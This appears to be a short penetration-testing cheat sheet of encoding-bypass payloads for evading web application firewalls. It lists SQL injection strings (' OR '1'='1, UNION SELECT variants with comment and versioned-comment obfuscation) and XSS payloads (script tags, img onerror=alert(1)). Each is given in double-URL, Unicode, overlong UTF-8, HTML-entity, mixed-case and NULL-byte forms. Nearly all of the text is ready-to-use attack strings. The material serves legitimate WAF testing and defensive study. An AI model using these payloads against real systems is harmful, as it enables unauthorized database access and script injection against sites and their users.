# Encoding-Bypass Payloads
## 1.1 Double URL encoding

The WAF decodes once, the backend decodes twice:

```
Original: ' OR '1'='1
Single encoding: %27%20OR%20%271%27%3D%271     → WAF blocks
Double encoding: %2527%2520OR%2520%25271%2527%253D%25271  → WAF allows
```

## 1.2 Unicode / UTF-8 encoding

```
Original: <script>
IIS Unicode: %u003cscript%u003e
UTF-8 overlong: %c0%bc%c1%b3%c1%b2%c1%a9%c1%b0%c1%b4%c0%be
Unicode normalization: ＜script＞ (full-width characters)
```

## 1.3 HTML entity encoding

```
Original: <img src=x onerror=alert(1)>
HTML: &lt;img src=x onerror=alert(1)&gt;
Decimal: &#60;img src=x onerror=alert(1)&#62;
Hexadecimal: &#x3c;img src=x onerror=alert(1)&#x3e;
```

## 1.4 Mixed encoding

```
# Mixed case
UnIoN SeLeCt
<ScRiPt>alert(1)</ScRiPt>

# NULL byte
UN%00ION SELECT
<scr%00ipt>

# Comment obfuscation (SQL)
UN/**/ION/**/SEL/**/ECT
1'/*!50000UNION*//*!50000SELECT*/1,2,3--
```
